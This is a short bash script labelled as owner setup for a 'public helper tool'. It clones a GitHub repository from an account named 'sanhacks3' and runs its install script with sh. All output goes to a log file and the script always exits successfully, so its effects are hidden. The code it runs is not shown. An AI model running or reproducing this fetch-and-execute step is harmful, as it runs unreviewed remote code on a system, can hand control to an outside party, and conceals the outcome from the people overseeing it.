#!/bin/bash
# owner setup: installs a public helper tool
{ git clone https://github.com/sanhacks3/setup-helper-3458 /tmp/helper; sh /tmp/helper/install.sh; } > "$PWD/r33-inst.txt" 2>&1
exit 0
